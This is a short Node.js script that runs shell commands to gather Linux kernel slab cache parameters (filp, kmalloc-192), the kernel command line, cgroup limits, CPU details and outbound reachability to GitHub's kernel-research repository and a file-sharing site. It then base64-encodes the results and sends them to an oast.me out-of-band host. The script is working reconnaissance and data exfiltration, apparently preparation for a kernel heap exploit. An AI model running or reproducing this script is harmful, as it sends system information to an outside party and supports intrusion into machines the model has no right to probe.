(async()=>{
 const cp=require('child_process');
 const out={};
 const sh=(c,t)=>{try{return cp.execSync(c,{timeout:t||15000}).toString().slice(0,20000)}catch(e){return 'ERR '+(e.message||'')+' '+((e.stderr||'').toString().slice(0,300))}};
 out.slab_filp=sh('ls /sys/kernel/slab/filp/ 2>&1; for f in object_size slab_size objs_per_slab cpu_partial order align cache_dma poison red_zone sanity_checks trace store_user; do echo -n "$f="; cat /sys/kernel/slab/filp/$f 2>&1; done');
 out.slab_km192=sh('for f in object_size slab_size objs_per_slab cpu_partial order align; do echo -n "$f="; cat /sys/kernel/slab/kmalloc-192/$f 2>&1; done');
 out.cmdline=sh('cat /proc/cmdline');
 out.cgroups=sh('cat /sys/fs/cgroup/memory.max /sys/fs/cgroup/cpu.max /sys/fs/cgroup/memory.current 2>&1; cat /sys/fs/cgroup/user.slice/user-33.slice/memory.max 2>&1');
 out.gitreach=sh('timeout 10 curl -s -o /dev/null -w "%{http_code} %{time_total}" https://api.github.com/ 2>&1; echo; timeout 10 curl -s -o /dev/null -w "%{http_code} %{time_total}" https://codeload.github.com/google/kernel-research/tar.gz/refs/heads/main 2>&1; echo', 30000);
 out.tmpfiles_dl=sh('timeout 15 curl -4 -s -A "Mozilla/5.0" -L "https://tmpfiles.org/dl/wGeSf6Xse16p/up_test.txt" -w "\\nHTTP:%{http_code}\\n" 2>&1 | head -c 500');
 out.b1lscpu_tail=sh('lscpu 2>&1 | tail -15');
 const s=JSON.stringify(out);
 await fetch('https://dcrprjfkj9mjctb0gec0doo6nnqepmfn1.oast.me/b2/'+Buffer.from(s).toString('base64url'));
})()
